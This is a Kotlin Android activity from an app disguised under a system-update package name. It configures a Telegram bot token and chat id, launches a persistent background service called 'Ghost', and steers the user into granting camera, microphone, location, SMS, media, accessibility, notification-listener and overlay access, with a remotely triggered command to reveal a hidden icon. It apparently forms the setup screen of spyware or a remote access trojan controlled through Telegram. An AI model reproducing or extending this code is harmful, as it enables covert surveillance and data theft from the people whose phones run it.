package com.sys.upd

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class Main : Activity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val me: Context = this
        val l = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
        }
        val tok = EditText(this).apply {
            hint = "token bot"
            setText(Cfg.token(me))
        }
        val cid = EditText(this).apply {
            hint = "chat id kamu"
            val cur = Cfg.chat(me)
            setText(if (cur == 0L) "" else cur.toString())
        }
        val stat = TextView(this)

        fun save() {
            val t = tok.text.toString().trim()
            val i = cid.text.toString().trim().toLongOrNull() ?: 0L
            if (t.isEmpty() || i == 0L) {
                stat.text = "isi token & chat id"
                return
            }
            Cfg.save(me, t, i)
            if (Build.VERSION.SDK_INT >= 33) ask(arrayOf("android.permission.POST_NOTIFICATIONS"))
            Ghost.up(me)
            stat.text = "tersimpan, service jalan"
        }

        l.addView(TextView(this).apply { text = "Setup" })
        l.addView(tok)
        l.addView(cid)

        l.addView(Button(this).apply {
            text = "Ambil chat id otomatis"
            setOnClickListener {
                val t = tok.text.toString().trim()
                if (t.isEmpty()) {
                    stat.text = "isi token dulu"
                } else {
                    Cfg.save(me, t, Cfg.chat(me))
                    stat.text = "mengambil... kirim /start ke bot"
                    Thread {
                        val id = Bot.lastChat(me)
                        this@Main.runOnUiThread {
                            if (id != null) {
                                cid.setText(id.toString())
                                stat.text = "chat id terisi"
                            } else {
                                stat.text = "belum ada pesan ke bot"
                            }
                        }
                    }.start()
                }
            }
        })

        l.addView(Button(this).apply {
            text = "Simpan & jalankan"
            setOnClickListener { save() }
        })

        l.addView(Button(this).apply {
            text = "Izin lengkap"
            setOnClickListener { perms() }
        })

        l.addView(Button(this).apply {
            text = "Baterai tanpa batas"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + packageName)))
            }
        })

        l.addView(Button(this).apply {
            text = "Izin overlay"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + packageName)))
            }
        })

        l.addView(Button(this).apply {
            text = "Aktifkan aksesibilitas"
            setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        })

        l.addView(Button(this).apply {
            text = "Aktifkan akses notifikasi"
            setOnClickListener {
                startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
            }
        })

        l.addView(Button(this).apply {
            text = "Tampilkan ikon"
            setOnClickListener { Cmd.run(me, "/icon_on") }
        })

        l.addView(stat)
        setContentView(ScrollView(this).apply { addView(l) })
        if (Cfg.ready(me)) Ghost.up(me)
    }

    private fun ask(p: Array<String>) {
        if (p.isNotEmpty()) runCatching { requestPermissions(p, 1) }
    }

    private fun perms() {
        val list = mutableListOf(
            "android.permission.CAMERA",
            "android.permission.RECORD_AUDIO",
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.READ_SMS"
        )
        if (Build.VERSION.SDK_INT >= 33) {
            list.add("android.permission.POST_NOTIFICATIONS")
            list.add("android.permission.READ_MEDIA_IMAGES")
            list.add("android.permission.READ_MEDIA_VIDEO")
        }
        ask(list.toTypedArray())
    }
}
